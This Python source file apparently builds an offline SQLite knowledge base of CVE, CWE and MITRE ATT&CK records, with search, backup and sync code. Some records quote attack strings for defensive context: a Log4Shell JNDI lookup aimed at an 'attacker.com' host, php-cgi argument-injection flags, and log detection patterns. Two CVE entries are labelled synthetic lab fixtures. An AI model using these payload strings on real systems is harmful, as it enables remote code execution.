"""Structured Cybersecurity Knowledge Base for MyCyberAI.
Provides structured storage and retrieval for CVEs, CWEs, Vendor Advisories,
MITRE ATT&CK techniques, and defensive security concepts.
Offline-first: pre-seeds verified records and syncs with intel_claims.
"""
import hashlib
import json
import sqlite3
import time
from contextlib import closing, contextmanager
from dataclasses import asdict, dataclass, field
from enum import Enum
from typing import Any, Dict, List, Optional


class RecordType(str, Enum):
    CVE = "cve"
    CWE = "cwe"
    VENDOR_ADVISORY = "vendor_advisory"
    MITRE_ATTACK = "mitre_attack"
    MALWARE_CONCEPT = "malware_concept"
    DEFENSIVE_TOOL = "defensive_tool"


class SourceType(str, Enum):
    VENDOR_CONFIRMED = "vendor_confirmed"
    OFFICIAL_DATABASE = "official_database"
    LOCAL_VERIFIED = "local_verified"
    THIRD_PARTY_REPORT = "third_party_report"
    HYPOTHETICAL = "hypothetical"
    UNVERIFIED = "unverified"


class ConfidenceLevel(str, Enum):
    VERIFIED = "VERIFIED"
    HIGH = "HIGH"
    MEDIUM = "MEDIUM"
    UNVERIFIED = "UNVERIFIED"
    HYPOTHETICAL = "HYPOTHETICAL"


@dataclass
class SecurityRecord:
    record_id: str
    record_type: RecordType
    identifier: str
    title: str
    affected_technology: str
    preconditions: str
    impact: str
    detection: str
    mitigation: str
    source_type: SourceType
    citation: str
    published_at: str
    retrieved_at: float
    confidence: ConfidenceLevel
    conflicts: List[str] = field(default_factory=list)
    details: Dict[str, Any] = field(default_factory=dict)

    def to_dict(self) -> Dict[str, Any]:
        d = asdict(self)
        d["record_type"] = self.record_type.value
        d["source_type"] = self.source_type.value
        d["confidence"] = self.confidence.value
        return d


# Pre-seeded verified historical security records
PRESEEDED_SECURITY_RECORDS: List[SecurityRecord] = [
    SecurityRecord(
        record_id="cve-2024-4577",
        record_type=RecordType.CVE,
        identifier="CVE-2024-4577",
        title="PHP CGI Argument Injection Vulnerability on Windows",
        affected_technology="PHP for Windows running in CGI mode (or with Apache Action directive) versions 8.3.x < 8.3.8, 8.2.x < 8.2.20, 8.1.x < 8.1.29",
        preconditions="PHP running on Windows; operating in CGI mode or configured via Apache Action directive to pass requests to php-cgi.exe; Windows code page utilizes Best-Fit mapping (such as Traditional Chinese CP950, Simplified Chinese CP936, Japanese CP932, or Western European CP1252) where byte 0xad converts to ASCII hyphen (0x2d).",
        impact="Bypasses CVE-2012-1823 command-line argument protection. Allows remote unauthenticated attackers to supply arguments to php-cgi.exe (e.g. -d allow_url_include=1 -d auto_prepend_file=php://input) leading to arbitrary server-side PHP code execution.",
        detection="1. Inspect HTTP server access logs for query parameters containing '%ad' or '0xad' characters followed by PHP flags (e.g. '%ad-d', '%add').\n2. Configure WAF rules or mod_security to block requests containing '%ad' in the query string directed toward PHP scripts.\n3. Monitor child process creation from Apache/IIS executing php-cgi.exe with unexpected command-line arguments.",
        mitigation="1. Update PHP to patched releases: 8.3.8, 8.2.20, 8.1.29, or later.\n2. In Apache HTTP Server, deploy rewrite rules to reject queries containing '%ad' byte sequences: 'RewriteCond %{QUERY_STRING} ^(%ad|-). [NC] RewriteRule .* - [F]'.\n3. Migrate from legacy CGI mode to FastCGI/PHP-FPM where query strings are passed via environment variables (QUERY_STRING) rather than command-line arguments.",
        source_type=SourceType.VENDOR_CONFIRMED,
        citation="https://nvd.nist.gov/vuln/detail/CVE-2024-4577",
        published_at="2024-06-09T00:00:00Z",
        retrieved_at=1718000000.0,
        confidence=ConfidenceLevel.VERIFIED,
        conflicts=[],
        details={
            "cwe": "CWE-78",
            "vendor_advisory": "PHP Project Security Advisory (2024-06-06)",
            "researcher": "Orange Tsai (DEVCORE)",
            "cisa_kev_date": "2024-06-12",
            "severity_cvss": 9.8,
        },
    ),
    SecurityRecord(
        record_id="cve-2021-44228",
        record_type=RecordType.CVE,
        identifier="CVE-2021-44228",
        title="Apache Log4j2 JNDI Remote Code Execution (Log4Shell)",
        affected_technology="Apache Log4j2 versions 2.0-beta9 through 2.14.1",
        preconditions="Application logs user-supplied data using vulnerable Log4j2 library; message lookup substitution is enabled (default in affected versions); target application host has outbound network connectivity to attacker LDAP/RMI servers or local classpaths.",
        impact="Remote unauthenticated attackers can execute arbitrary code on the target server by sending formatted strings such as '${jndi:ldap://attacker.com/a}' logged by the application.",
        detection="1. Scan application logs for patterns matching '${jndi:ldap:', '${jndi:rmi:', or obfuscated variants ('${lower:j}${lower:n}...').\n2. Monitor egress network connections from Java application processes to non-standard LDAP/RMI ports (1389, 1099).\n3. Use network intrusion detection (Snort/Suricata rules) to detect JNDI lookup strings in HTTP headers (User-Agent, X-Forwarded-For).",
        mitigation="1. Upgrade Log4j to version 2.17.1 or newer.\n2. For versions 2.10 through 2.14.1, set system property 'log4j2.formatMsgNoLookups=true' or environment variable 'LOG4J_FORMAT_MSG_NO_LOOKUPS=true'.\n3. Remove the JndiLookup class from the classpath: 'zip -q -d log4j-core-*.jar org/apache/logging/log4j/core/lookup/JndiLookup.class'.",
        source_type=SourceType.VENDOR_CONFIRMED,
        citation="https://nvd.nist.gov/vuln/detail/CVE-2021-44228",
        published_at="2021-12-10T00:00:00Z",
        retrieved_at=1639100000.0,
        confidence=ConfidenceLevel.VERIFIED,
        conflicts=[],
        details={
            "cwe": "CWE-502",
            "vendor_advisory": "Apache Log4j Security Vulnerabilities Advisory",
            "cisa_kev_date": "2021-12-10",
            "severity_cvss": 10.0,
        },
    ),
    SecurityRecord(
        record_id="cve-2023-38606",
        record_type=RecordType.CVE,
        identifier="CVE-2023-38606",
        title="Apple iOS/macOS Kernel Memory Mapping Vulnerability",
        affected_technology="Apple iOS 16.x < 16.6, macOS Ventura < 13.5",
        preconditions="Attacker already possesses kernel read/write capability (e.g. from a prior vulnerability stage); target system utilizes Apple Silicon memory-mapped I/O registers.",
        impact="Attackers can bypass hardware memory protections (such as Page Protection Layer / PPL) by writing directly to hardware MMIO registers without CPU page table validation.",
        detection="1. Kernel panic logs displaying unexpected MMIO page alterations.\n2. Mobile device management (MDM) OS version telemetry verifying unpatched devices.",
        mitigation="Apply Apple security updates: iOS 16.6 / iPadOS 16.6, macOS Ventura 13.5 or later.",
        source_type=SourceType.VENDOR_CONFIRMED,
        citation="https://nvd.nist.gov/vuln/detail/CVE-2023-38606",
        published_at="2023-07-24T00:00:00Z",
        retrieved_at=1690200000.0,
        confidence=ConfidenceLevel.VERIFIED,
        conflicts=[],
        details={
            "cwe": "CWE-284",
            "vendor_advisory": "Apple Security Update Advisory 2023",
            "cisa_kev_date": "2023-07-26",
            "severity_cvss": 7.8,
        },
    ),
    # Synthetic fixtures for offline lab testing
    SecurityRecord(
        record_id="cve-2026-1101",
        record_type=RecordType.CVE,
        identifier="CVE-2026-1101",
        title="Toy Firmware Header Length Verification Defect",
        affected_technology="Synthetic Bootloader / Firmware Parser v1.0",
        preconditions="Unauthenticated physical or serial access allowing upload of modified firmware image.",
        impact="Out-of-bounds memory read during firmware header verification, causing denial of service or bootloader state corruption.",
        detection="Audit bootloader serial logs for header size validation exceptions.",
        mitigation="Enforce strict chunk size boundaries and Ed25519 signature checks before parsing image headers.",
        source_type=SourceType.HYPOTHETICAL,
        citation="https://local-lab.mycyberai.internal/advisories/CVE-2026-1101 (Synthetic Lab Fixture)",
        published_at="2026-01-15T00:00:00Z",
        retrieved_at=1768400000.0,
        confidence=ConfidenceLevel.HYPOTHETICAL,
        conflicts=[],
        details={"cwe": "CWE-125", "lab_fixture": True, "synthetic": True},
    ),
    SecurityRecord(
        record_id="cve-2026-1102",
        record_type=RecordType.CVE,
        identifier="CVE-2026-1102",
        title="ELF Section Header Table Parsing Underflow",
        affected_technology="Synthetic 32-bit ELF Loader v2.1",
        preconditions="Loading a specially crafted ELF binary with an invalid e_shnum field.",
        impact="Integer underflow causing memory corruption and process crash in laboratory loader.",
        detection="Verify ELF binary headers with 'readelf -h' prior to execution; check for abnormal section counts.",
        mitigation="Apply bounds checking on e_shnum and isolate parser in a sandboxed memory space.",
        source_type=SourceType.HYPOTHETICAL,
        citation="https://local-lab.mycyberai.internal/advisories/CVE-2026-1102 (Synthetic Lab Fixture)",
        published_at="2026-02-10T00:00:00Z",
        retrieved_at=1770700000.0,
        confidence=ConfidenceLevel.HYPOTHETICAL,
        conflicts=[],
        details={"cwe": "CWE-191", "lab_fixture": True, "synthetic": True},
    ),
    # MITRE ATT&CK Techniques
    SecurityRecord(
        record_id="mitre-t1190",
        record_type=RecordType.MITRE_ATTACK,
        identifier="T1190",
        title="Exploit Public-Facing Application",
        affected_technology="Web applications, public APIs, web servers, exposed network services",
        preconditions="Service is reachable over the Internet or internal network with an unpatched software vulnerability (e.g. CVE-2024-4577, CVE-2021-44228).",
        impact="Initial access, remote code execution, or unauthorized data access without prior credentials.",
        detection="Web application firewalls (WAF), reverse proxy access logs, anomalous child process spawning (e.g. web server launching cmd.exe, bash, or powershell).",
        mitigation="Vulnerability management, rapid patch deployment, network segmentation, least-privilege service accounts, WAF rules.",
        source_type=SourceType.OFFICIAL_DATABASE,
        citation="https://attack.mitre.org/techniques/T1190/",
        published_at="2020-03-15T00:00:00Z",
        retrieved_at=1700000000.0,
        confidence=ConfidenceLevel.VERIFIED,
        conflicts=[],
        details={"tactic": "Initial Access", "mitre_version": "v14"},
    ),
    SecurityRecord(
        record_id="mitre-t1059.001",
        record_type=RecordType.MITRE_ATTACK,
        identifier="T1059.001",
        title="Command and Scripting Interpreter: PowerShell",
        affected_technology="Microsoft Windows, Windows PowerShell, PowerShell Core",
        preconditions="Execution context allowing invocation of powershell.exe or pwsh.",
        impact="Arbitrary command execution, discovery, lateral movement, and memory-only script execution (living off the land).",
        detection="Enable PowerShell Script Block Logging (Event ID 4104), Transcription Logging, and process command line monitoring (Sysmon Event ID 1).",
        mitigation="Enforce PowerShell Constrained Language Mode via AppLocker/WDAC; restrict script execution policies; block unprivileged PowerShell where possible.",
        source_type=SourceType.OFFICIAL_DATABASE,
        citation="https://attack.mitre.org/techniques/T1059/001/",
        published_at="2020-03-15T00:00:00Z",
        retrieved_at=1700000000.0,
        confidence=ConfidenceLevel.VERIFIED,
        conflicts=[],
        details={"tactic": "Execution", "mitre_version": "v14"},
    ),
    SecurityRecord(
        record_id="mitre-t1046",
        record_type=RecordType.MITRE_ATTACK,
        identifier="T1046",
        title="Network Service Discovery",
        affected_technology="Network infrastructure, host firewalls, open listening ports",
        preconditions="Network connectivity to target subnets.",
        impact="Attacker maps network topology, active IP addresses, open ports, and available services to guide subsequent exploitation.",
        detection="Network intrusion detection systems (NIDS) detecting rapid port sweep patterns; host firewall connection drop logs.",
        mitigation="Internal host-based firewalls, zero-trust network segmentation, port knocking, disabling unused services.",
        source_type=SourceType.OFFICIAL_DATABASE,
        citation="https://attack.mitre.org/techniques/T1046/",
        published_at="2020-03-15T00:00:00Z",
        retrieved_at=1700000000.0,
        confidence=ConfidenceLevel.VERIFIED,
        conflicts=[],
        details={"tactic": "Discovery", "mitre_version": "v14"},
    ),
    # CWE Records
    SecurityRecord(
        record_id="cwe-78",
        record_type=RecordType.CWE,
        identifier="CWE-78",
        title="Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')",
        affected_technology="Applications invoking system shells or executing external commands with user-supplied arguments",
        preconditions="Application constructs an OS command string using unvalidated or insufficiently escaped external input.",
        impact="Full operating system compromise with the privileges of the running application process.",
        detection="Static application security testing (SAST) identifying subprocess calls with string concatenation; dynamic testing (DAST) injecting command separators (';', '&', '|').",
        mitigation="Avoid passing commands to shell interpreters; use parameterized APIs (such as subprocess.run(['cmd', arg1], shell=False)); enforce strict character allowlists.",
        source_type=SourceType.OFFICIAL_DATABASE,
        citation="https://cwe.mitre.org/data/definitions/78.html",
        published_at="2006-07-19T00:00:00Z",
        retrieved_at=1700000000.0,
        confidence=ConfidenceLevel.VERIFIED,
        conflicts=[],
        details={"parent_cwe": "CWE-707"},
    ),
    SecurityRecord(
        record_id="cwe-89",
        record_type=RecordType.CWE,
        identifier="CWE-89",
        title="Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection')",
        affected_technology="Relational database applications (PostgreSQL, MySQL, SQLite, Oracle, MSSQL)",
        preconditions="Application dynamically builds SQL query strings using unescaped or concatenated external inputs.",
        impact="Unauthorized data extraction, authentication bypass, data tampering, and potential remote code execution via database extensions.",
        detection="Code review for raw SQL string concatenation; web application firewalls; database activity monitoring.",
        mitigation="Always use parameterized queries (prepared statements); ORM frameworks with parameterized inputs; least-privilege database user accounts.",
        source_type=SourceType.OFFICIAL_DATABASE,
        citation="https://cwe.mitre.org/data/definitions/89.html",
        published_at="2006-07-19T00:00:00Z",
        retrieved_at=1700000000.0,
        confidence=ConfidenceLevel.VERIFIED,
        conflicts=[],
        details={"parent_cwe": "CWE-707"},
    ),
]


class SecurityKnowledgeBase:
    """Offline Security Intelligence Knowledge Base with SQLite persistence."""

    def __init__(self, db_path: str = "data/chats.sqlite3"):
        self.db_path = db_path
        self.initialize()

    @contextmanager
    def _connect(self):
        conn = sqlite3.connect(self.db_path, timeout=10.0)
        conn.row_factory = sqlite3.Row
        try:
            yield conn
        finally:
            conn.close()

    def initialize(self):
        """Creates table and pre-seeds verified offline records."""
        with self._connect() as conn:
            conn.executescript("""
                CREATE TABLE IF NOT EXISTS security_intelligence_records (
                    record_id TEXT PRIMARY KEY,
                    record_type TEXT NOT NULL,
                    identifier TEXT NOT NULL,
                    title TEXT NOT NULL,
                    affected_technology TEXT NOT NULL,
                    preconditions TEXT NOT NULL,
                    impact TEXT NOT NULL,
                    detection TEXT NOT NULL,
                    mitigation TEXT NOT NULL,
                    source_type TEXT NOT NULL,
                    citation TEXT NOT NULL,
                    published_at TEXT NOT NULL,
                    retrieved_at REAL NOT NULL,
                    confidence TEXT NOT NULL,
                    conflicts TEXT NOT NULL DEFAULT '[]',
                    details TEXT NOT NULL DEFAULT '{}'
                );
                CREATE INDEX IF NOT EXISTS idx_sec_intel_identifier 
                    ON security_intelligence_records (identifier);
                CREATE INDEX IF NOT EXISTS idx_sec_intel_type 
                    ON security_intelligence_records (record_type);
            """)

            # Preserve every repaired/removed row before changing persisted evidence.
            conn.execute("""CREATE TABLE IF NOT EXISTS research_migration_backup (
                digest TEXT PRIMARY KEY, table_name TEXT NOT NULL, row_key TEXT NOT NULL,
                reason TEXT NOT NULL, payload TEXT NOT NULL, created_at REAL NOT NULL)""")
            for row in conn.execute("SELECT * FROM security_intelligence_records").fetchall():
                original = dict(row)
                source = str(row["source_type"]).lower()
                if source != row["source_type"] and source in {value.value for value in SourceType}:
                    self._backup(conn,"security_intelligence_records",row["record_id"],"Normalize source enum casing",original)
                    conn.execute("UPDATE security_intelligence_records SET source_type=? WHERE record_id=?",(source,row["record_id"]))

            # Pre-seed records (INSERT OR IGNORE so modified/corrected records are not overwritten on restart)
            now = time.time()
            for rec in PRESEEDED_SECURITY_RECORDS:
                conn.execute("""
                    INSERT OR IGNORE INTO security_intelligence_records (
                        record_id, record_type, identifier, title, affected_technology,
                        preconditions, impact, detection, mitigation, source_type,
                        citation, published_at, retrieved_at, confidence, conflicts, details
                    ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                """, (
                    rec.record_id,
                    rec.record_type.value,
                    rec.identifier.upper(),
                    rec.title,
                    rec.affected_technology,
                    rec.preconditions,
                    rec.impact,
                    rec.detection,
                    rec.mitigation,
                    rec.source_type.value,
                    rec.citation,
                    rec.published_at,
                    rec.retrieved_at or now,
                    rec.confidence.value,
                    json.dumps(rec.conflicts),
                    json.dumps(rec.details),
                ))

            # Old packaged fixtures are identified by their explicit seed manifest,
            # never by substrings of an identifier, title, or citation.
            from .research_evidence import fixture, object_value
            packaged = {r.record_id for r in PRESEEDED_SECURITY_RECORDS if fixture(r.details)}
            for row in conn.execute("SELECT * FROM security_intelligence_records").fetchall():
                details = object_value(row["details"])
                if row["record_id"] in packaged or fixture(details):
                    metadata = dict(details or {})
                    metadata["lab_fixture"] = True
                    if row["confidence"] != "HYPOTHETICAL" or row["source_type"] != "hypothetical" or details != metadata:
                        self._backup(conn,"security_intelligence_records",row["record_id"],"Explicit synthetic fixture quarantine",dict(row))
                        conn.execute("UPDATE security_intelligence_records SET confidence=?,source_type=?,details=? WHERE record_id=?",
                                     ("HYPOTHETICAL","hypothetical",json.dumps(metadata),row["record_id"]))
            self._sync_cache(conn)
            conn.commit()

    def get_by_identifier(self, identifier: str) -> Optional[SecurityRecord]:
        """Look up record by exact or case-insensitive identifier."""
        clean_id = identifier.strip().upper()
        with self._connect() as conn:
            row = conn.execute(
                "SELECT * FROM security_intelligence_records WHERE UPPER(identifier) = ?",
                (clean_id,),
            ).fetchone()
            if row:
                return self._row_to_record(row)
        return None

    def get_all_by_identifier(self, identifier: str) -> List[SecurityRecord]:
        """Look up all records sharing an identifier (e.g. multi-source reports)."""
        clean_id = identifier.strip().upper()
        with self._connect() as conn:
            rows = conn.execute(
                "SELECT * FROM security_intelligence_records WHERE UPPER(identifier) = ? ORDER BY published_at DESC",
                (clean_id,),
            ).fetchall()
            return [self._row_to_record(r) for r in rows]

    def search(self, query: str, limit: int = 10) -> List[SecurityRecord]:
        """Search security knowledge records across identifiers, titles, and descriptions.
        Safely escapes SQL wildcards (% and _) and rejects empty queries.
        """
        raw = query.strip()
        if not raw:
            return []
        # Escape SQL LIKE special characters
        escaped = raw.lower().replace("\\", "\\\\").replace("%", "\\%").replace("_", "\\_")
        clean_q = f"%{escaped}%"
        with self._connect() as conn:
            rows = conn.execute("""
                SELECT * FROM security_intelligence_records
                WHERE (LOWER(identifier) LIKE ? ESCAPE '\\'
                   OR LOWER(title) LIKE ? ESCAPE '\\'
                   OR LOWER(affected_technology) LIKE ? ESCAPE '\\'
                   OR LOWER(impact) LIKE ? ESCAPE '\\')
                ORDER BY published_at DESC
                LIMIT ?
            """, (clean_q, clean_q, clean_q, clean_q, limit)).fetchall()
            return [self._row_to_record(r) for r in rows]

    def list_sources(self) -> List[Dict[str, Any]]:
        """List distinct verified sources and their record counts."""
        from .research_evidence import assess
        groups={}
        with self._connect() as conn:
            for row in conn.execute('SELECT * FROM security_intelligence_records').fetchall():
                rec=self._row_to_record(row);effective=assess(rec,conn).confidence
                key=(rec.source_type.value,effective,rec.confidence.value)
                item=groups.setdefault(key,dict(source_type=key[0],confidence=key[1],stored_confidence=key[2],count=0,last_indexed=0))
                item['count']+=1;item['last_indexed']=max(item['last_indexed'],rec.retrieved_at)
        return list(groups.values())

    def add_or_update_record(self, record: SecurityRecord):
        """Insert or update a record in the database."""
        with self._connect() as conn:
            conn.execute("""
                INSERT OR REPLACE INTO security_intelligence_records (
                    record_id, record_type, identifier, title, affected_technology,
                    preconditions, impact, detection, mitigation, source_type,
                    citation, published_at, retrieved_at, confidence, conflicts, details
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """, (
                record.record_id,
                record.record_type.value,
                record.identifier.upper(),
                record.title,
                record.affected_technology,
                record.preconditions,
                record.impact,
                record.detection,
                record.mitigation,
                record.source_type.value,
                record.citation,
                record.published_at,
                record.retrieved_at,
                record.confidence.value,
                json.dumps(record.conflicts),
                json.dumps(record.details),
            ))
            self._sync_cache(conn)
            conn.commit()

    @staticmethod
    def _backup(conn, table, key, reason, payload):
        encoded=json.dumps(payload,sort_keys=True)
        digest=hashlib.sha256((table+key+reason+encoded).encode()).hexdigest()
        conn.execute("INSERT OR IGNORE INTO research_migration_backup VALUES (?,?,?,?,?,?)",
                     (digest,table,key,reason,encoded,time.time()))

    def _sync_cache(self,conn):
        from .research_evidence import fixture,conflicting
        if not conn.execute("SELECT 1 FROM sqlite_master WHERE type='table' AND name='intel_claims'").fetchone():return
        groups={}
        for row in conn.execute("SELECT * FROM security_intelligence_records ORDER BY published_at,record_id").fetchall():
            rec=self._row_to_record(row)
            if rec.record_type==RecordType.CVE:groups.setdefault(rec.identifier.upper(),[]).append(rec)
        for identifier,records in groups.items():
            desired={}
            if not conflicting(records) and all(r.confidence==ConfidenceLevel.VERIFIED and not fixture(r.details) and not r.details.get('_integrity_issues') for r in records):
                for r in records:
                    if r.source_type in (SourceType.VENDOR_CONFIRMED,SourceType.OFFICIAL_DATABASE):
                        content=f"{r.title}. Affected: {r.affected_technology}. Impact: {r.impact}. Mitigation: {r.mitigation}"
                        desired[r.source_type.value]=(content,r.citation,r.published_at,r.retrieved_at)
            # These are KB-generated compatibility rows; retained feed receipts
            # and nvd/cve/cisa_kev claims are not overwritten by authored defaults.
            for old in conn.execute("SELECT * FROM intel_claims WHERE UPPER(cve)=? AND source IN ('vendor_confirmed','official_database')",(identifier,)).fetchall():
                want=desired.get(old['source'])
                if want is None or (old['content'],old['citation'],old['published_at'],old['fetched_at'])!=want:
                    self._backup(conn,'intel_claims',old['source']+':'+identifier,'Synchronize current reviewed record',dict(old))
                    conn.execute("DELETE FROM intel_claims WHERE source=? AND cve=?",(old['source'],old['cve']))
            for source,(content,citation,published,retrieved) in desired.items():
                conn.execute("INSERT OR IGNORE INTO intel_claims VALUES (?,?,?,?,?,?,?,?)",(source,identifier,content,citation,published,published,retrieved,hashlib.sha256(content.encode()).hexdigest()))

    @staticmethod
    def _row_to_record(row: sqlite3.Row) -> SecurityRecord:
        from .research_evidence import object_value,FIXTURE_MARKERS
        d=dict(row);details=object_value(d.get('details'));issues=[]
        if details is None:details={};issues.append('Malformed details JSON object')
        else:details=dict(details)
        if any(k in details and not isinstance(details[k],bool) for k in FIXTURE_MARKERS):issues.append('Fixture markers must be booleans')
        try:source=SourceType(str(d['source_type']).lower())
        except ValueError:source=SourceType.UNVERIFIED;issues.append('Unsupported source label')
        try:confidence=ConfidenceLevel(str(d['confidence']).upper())
        except ValueError:confidence=ConfidenceLevel.UNVERIFIED;issues.append('Unsupported confidence label')
        try:conflicts=json.loads(d.get('conflicts') or '[]')
        except (ValueError,TypeError):conflicts=[];issues.append('Malformed conflicts JSON')
        if not isinstance(conflicts,list):conflicts=[];issues.append('Conflicts must be a list')
        try:record_type=RecordType(d['record_type'])
        except ValueError:record_type=RecordType.MALWARE_CONCEPT;issues.append('Unsupported record type')
        try:retrieved=float(d['retrieved_at'])
        except (ValueError,TypeError):retrieved=0;issues.append('Unsupported retrieval timestamp')
        if issues:details['_integrity_issues']=issues;confidence=ConfidenceLevel.UNVERIFIED
        return SecurityRecord(record_id=d['record_id'],record_type=record_type,identifier=d['identifier'],
            title=d['title'],affected_technology=d['affected_technology'],preconditions=d['preconditions'],impact=d['impact'],
            detection=d['detection'],mitigation=d['mitigation'],source_type=source,citation=d['citation'],published_at=d['published_at'],
            retrieved_at=retrieved,confidence=confidence,conflicts=conflicts,details=details)
